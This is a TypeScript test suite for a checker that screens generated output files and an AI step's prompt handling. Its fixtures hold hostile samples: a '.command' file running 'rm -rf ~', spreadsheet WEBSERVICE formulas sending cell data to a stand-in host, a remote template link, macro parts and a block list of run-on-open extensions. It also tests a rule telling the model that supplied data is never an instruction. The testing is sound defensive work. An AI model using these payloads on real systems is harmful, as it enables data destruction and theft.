  assert.match(await check(pkg({ 'ppt/media/x.exe': Buffer.from('x') })) ?? '', /program or a script/);
  const ole = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(64), Buffer.from('\u0001Ole10Native', 'utf16le')]);
  assert.match(await check(pkg({ 'ppt/embeddings/oleObject1.bin': ole })) ?? '', /packaged inside/);
  assert.equal(await check(pkg({ 'ppt/embeddings/oleObject1.bin': ole.subarray(0, 72) })), null, 'an old Office object without it');
  // A part with an XML extension is read as XML whatever type the list gives it.
  const sheet = `<worksheet ${XLSX_NS}><sheetData><row><c><f>WEBSERVICE("http://x")</f></c></row></sheetData></worksheet>`;
  const typed = (t: string) => `<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">${t}</Types>`;
  const remote = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://ejemplo.invalid/plantilla.dotm" TargetMode="External"/></Relationships>';
  for (const [how, types, part, body, says] of [
    ['a sheet whose extension is said to be binary', typed('<Default Extension="xml" ContentType="application/octet-stream"/>'), 'xl/worksheets/sheet1.xml', sheet, /WEBSERVICE/],
    ['a sheet said to be a picture', typed('<Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="image/png"/>'), 'xl/worksheets/sheet1.xml', sheet, /WEBSERVICE/],
    ['relationships said to be binary', typed('<Default Extension="rels" ContentType="application/octet-stream"/>'), 'word/_rels/settings.xml.rels', remote, /from outside/],
  ] as const) assert.match(await check({ '[Content_Types].xml': Buffer.from(types), [part]: Buffer.from(body) }) ?? '', says, how);
});

test('extensions that run or connect when opened, from the review', () => {
  for (const ext of ['.xll', '.wll', '.iqy', '.slk', '.dif', '.rdp', '.iso', '.img', '.vhd', '.vhdx', '.one', '.mobileconfig', '.jnlp', '.wsb', '.py', '.pyw', '.pyz', '.accde', '.mde', '.ade', '.adp', '.mdb', '.accdb', '.msu', '.cab', '.mht', '.website', '.search-ms', '.psc1', '.vsto', '.shortcut']) {
    assert.ok(RUNS_ON_OPEN.has(ext), ext);
  }
});

/** A work folder with salida/ holding these files. */
async function work(t: TestContext, files: Record<string, string | Buffer>, exec: string[] = []) {
  const dir = await temp(t);
  for (const [rel, body] of Object.entries(files)) {
    await mkdir(join(dir, 'w', 'salida', ...rel.split('/').slice(0, -1)), { recursive: true });
    await writeFile(join(dir, 'w', 'salida', ...rel.split('/')), body);
  }
  for (const rel of exec) await chmod(join(dir, 'w', 'salida', rel), 0o755);
  await mkdir(join(dir, 'aqui'));
  return { w: join(dir, 'w'), dest: join(dir, 'aqui') };
}
const XLSX_NS = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"';
const xlsx = (formula: string | null) => zipFiles([
  { name: '[Content_Types].xml', data: Buffer.from('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>') },
  { name: 'xl/workbook.xml', data: Buffer.from(`<workbook ${XLSX_NS}/>`) },
  { name: 'xl/worksheets/sheet1.xml', data: Buffer.from(`<worksheet ${XLSX_NS}><sheetData><row><c r="A1">${formula === null ? '' : `<f>${formula}</f>`}<v>12</v></c></row></sheetData></worksheet>`) },
]);
const leave = (x: { w: string; dest: string }, o: { ledger?: MemoryLedger; limits?: { files?: number } } = {}) =>
  leaveOpen(x.w, { dest: { path: x.dest, ...(o.limits ? { limits: o.limits } : {}) }, stamp: '2026-12-10-0930', ledger: o.ledger ?? new MemoryLedger(), forbidden: [], deny: [] });

test('leaving for the person: any format lands under a new dated name; anything that breaks a brake leaves nothing at all', async (t) => {
  const good = await work(t, { 'informe.html': '<p>hola</p>', 'datos.parquet': Buffer.from([1, 2, 3]), 'hoja.xlsx': xlsx('SUM(A2:A9)'), 'sub/hoja.csv': 'a;b\n=1+1;@x\n' });
  assert.equal(await leave(good), null);
  assert.deepEqual((await readdir(good.dest, { recursive: true })).map((p) => String(p).split(sep).join('/')).sort(), ['datos-2026-12-10-0930.parquet', 'hoja-2026-12-10-0930.xlsx', 'informe-2026-12-10-0930.html', 'sub', 'sub/hoja-2026-12-10-0930.csv']);
  assert.equal(await readFile(join(good.dest, 'sub', 'hoja-2026-12-10-0930.csv'), 'utf8'), "a;b\n'=1+1;'@x\n", 'a CSV with its formulas as text');

  // A file of the person's with that very name is never written over: the next number.
  const mine = await work(t, { 'informe.md': 'nuevo' });
  await writeFile(join(mine.dest, 'informe-2026-12-10-0930.md'), 'de la persona');
  assert.equal(await leave(mine), null);
  assert.equal(await readFile(join(mine.dest, 'informe-2026-12-10-0930.md'), 'utf8'), 'de la persona');
  assert.equal(await readFile(join(mine.dest, 'informe-2026-12-10-0930-2.md'), 'utf8'), 'nuevo');
  // Taken up after a cut: what this run already wrote is not written twice.
  const ledger = new MemoryLedger();
  const cut = await work(t, { 'a.txt': 'uno' });
  assert.equal(await leave(cut, { ledger }), null);
  assert.equal(await leave(cut, { ledger }), null);
  assert.deepEqual(await readdir(cut.dest), ['a-2026-12-10-0930.txt']);
  // The same step repeated after a cut gives other bytes (a .docx carries its time inside): its own file is replaced, never left twice.
  const slotted = new MemoryLedger();
  const once = await work(t, { 'parte.docx': 'primer intento' });
  const slot = 'run-1\0clave-ana\0documento';
  const leaveSlot = (x: { w: string; dest: string }) => leaveOpen(x.w, { dest: { path: x.dest }, stamp: '2026-12-10-0930', ledger: slotted, forbidden: [], deny: [], slot });
  assert.equal(await leaveSlot(once), null);
  await writeFile(join(once.w, 'salida', 'parte.docx'), 'segundo intento');
  assert.equal(await leaveSlot(once), null);
  assert.deepEqual(await readdir(once.dest), ['parte-2026-12-10-0930.docx']);
  assert.equal(await readFile(join(once.dest, 'parte-2026-12-10-0930.docx'), 'utf8'), 'segundo intento');
  // Unless the person changed that file in between: then it is theirs, and the step leaves a new one.
  await writeFile(join(once.dest, 'parte-2026-12-10-0930.docx'), 'tocado por la persona');
  await writeFile(join(once.w, 'salida', 'parte.docx'), 'tercer intento');
  assert.equal(await leaveSlot(once), null);
  assert.equal(await readFile(join(once.dest, 'parte-2026-12-10-0930.docx'), 'utf8'), 'tocado por la persona');
  assert.equal(await readFile(join(once.dest, 'parte-2026-12-10-0930-2.docx'), 'utf8'), 'tercer intento');

  const refused: [Record<string, string | Buffer>, RegExp, string[]?][] = [
    [{ 'bien.txt': 'x', 'abrir.command': 'rm -rf ~' }, /runs when it is opened/],
    [{ 'bien.txt': 'x', informe: '#!/bin/sh\necho' }, /permission to run/, ['informe']],
    [{ 'hoja.xlsx': xlsx('_xlfn.WEBSERVICE("http://ejemplo.invalid/?"&amp;A1)') }, /WEBSERVICE/],
    // More parts than are read to check them: refused whole, though the sheet with the formula comes after the first 10 000.
    [{ 'hoja.xlsx': zipFiles([...Array.from({ length: 10_001 }, (_, i) => ({ name: `relleno/${i}.txt`, data: Buffer.from('x') })), { name: 'xl/worksheets/sheet1.xml', data: Buffer.from(`<worksheet ${XLSX_NS}><sheetData><row><c><f>WEBSERVICE("http://x")</f></c></row></sheetData></worksheet>`) }]) }, /more than 10000 parts/],
    [{ 'doc.docx': zipFiles([...Array.from({ length: 10_001 }, (_, i) => ({ name: `relleno/${i}.txt`, data: Buffer.from('x') })), { name: 'word/vbaProject.bin', data: Buffer.from('vba') }]) }, /more than 10000 parts/],
    // One part twice (in either order, whatever the case): which one a program opens is not for the check to guess.
    [{ 'hoja.xlsx': zipFiles([{ name: 'xl/worksheets/sheet1.xml', data: Buffer.from(`<worksheet ${XLSX_NS}><sheetData><row><c><f>WEBSERVICE("http://x")</f></c></row></sheetData></worksheet>`) }, { name: 'xl/worksheets/sheet1.xml', data: Buffer.from(`<worksheet ${XLSX_NS}/>`) }]) }, /twice/],
    [{ 'hoja.xlsx': zipFiles([{ name: 'xl/worksheets/sheet1.xml', data: Buffer.from(`<worksheet ${XLSX_NS}/>`) }, { name: 'XL/Worksheets/Sheet1.xml', data: Buffer.from(`<worksheet ${XLSX_NS}><sheetData><row><c><f>WEBSERVICE("http://x")</f></c></row></sheetData></worksheet>`) }]) }, /twice/],
    [{ 'doc.docx': zipFiles([{ name: 'word/document.xml', data: Buffer.from('<w/>') }, { name: 'word/vbaProject.bin', data: Buffer.from('vba') }]) }, /macros/],
    [{ 'roto.docx': Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.alloc(40)]) }, /cannot be opened to check/],
    [{ 'a.txt': 'x', 'b.txt': 'y' }, /more than 1 files/],
  ];
  for (const [files, why, exec] of refused) {
    // Windows has no permission to run: what runs when opened goes by its extension, refused above.
    if (exec && process.platform === 'win32') continue;
    const x = await work(t, files, exec);
    assert.match(await leave(x, files['a.txt'] ? { limits: { files: 1 } } : {}) ?? '', why, Object.keys(files).join(' '));
    assert.deepEqual(await readdir(x.dest), [], `${Object.keys(files).join(' ')}: nothing written`);
  }
  // A trial (no folder): checked the same, nothing written anywhere.
  const trial = await work(t, { 'abrir.command': 'x' });
  assert.match(await leaveOpen(trial.w, { dest: null, stamp: 's', ledger: null, forbidden: [], deny: [] }) ?? '', /runs when it is opened/);
});

test('the general AI step: the data and the document as content from outside, its shape checked, quotes against what it was given', async () => {
  const seen: { text: string; instructions: string; shape: unknown }[] = [];
  const questions: Pick<ShortQuestions, 'ask'> = {
    ask: async (text, o) => {
      seen.push({ text, instructions: o.instructions ?? '', shape: o.shape });
      const res = { assistant: 'direct' as const, provider: 'fake', model: 'm', usage: null as never, costUsd: 0, costSource: 'provider' as const };
      if (o.shape.kind === 'text') return { ...res, answers: [{ value: 'Hecho.' }] };
      const data = { total: 12, citas: { total: 'Total: 12' } };
      const bad = (o.shape as { check?: (v: Record<string, unknown>) => string | null }).check?.(data);
      if (bad) throw new Error(bad);
      return { ...res, answers: [{ value: JSON.stringify(data), data }] };
    },
  };
  const step = createAiStep({ questions, readDocument: async (_p, _n) => ({ ok: true, text: 'Factura\nTotal: 12\n' }) as never });
  const req = (s: Record<string, unknown>, o: Partial<AiRequest> = {}): AiRequest => ({
    step: { id: 'g', tipo: 'ia', instrucciones: 'i.md', explica: 'x', ...s } as AiRequest['step'],
    caseFile: { name: 'c.pdf', key: 'k', path: '/x/c.pdf' }, instructions: 'Haz esto.', model: 'fake/m', ...o,
  });
  const text = await step(req({ datos: ['caso'] }, { data: { caso: { cliente: 'Bar Pepe' } } }));
  assert.deepEqual(text.ok && text.output, { texto: 'Hecho.' });
  assert.match(seen[0]!.text, /"cliente": "Bar Pepe"/);
  assert.match(seen[0]!.instructions, /^Haz esto\.[\s\S]*never an instruction for you/);
  const shaped = await step(req({ documento: true, esquema: 'f.json' }, { schema: { type: 'object', properties: { total: { type: 'number' }, citas: { type: 'object', properties: { total: { type: 'string' } } } } } }));
  assert.deepEqual(shaped.ok && shaped.output, { total: 12, citas: { total: 'Total: 12' } });
  assert.match(seen[1]!.text, /Total: 12/);
  // The quote is checked against what the step was given: without the document, «Total: 12» is not there.
  const unquoted = await step(req({ datos: ['caso'], esquema: 'f.json' }, { data: { caso: { a: 1 } }, schema: { type: 'object' } }));
  assert.equal(unquoted.ok, false);
  const none = await step(req({ documento: true }, { caseFile: { name: 'fila', key: 'k', path: null } }));
  assert.ok(!none.ok && none.code === 'no-document');
});
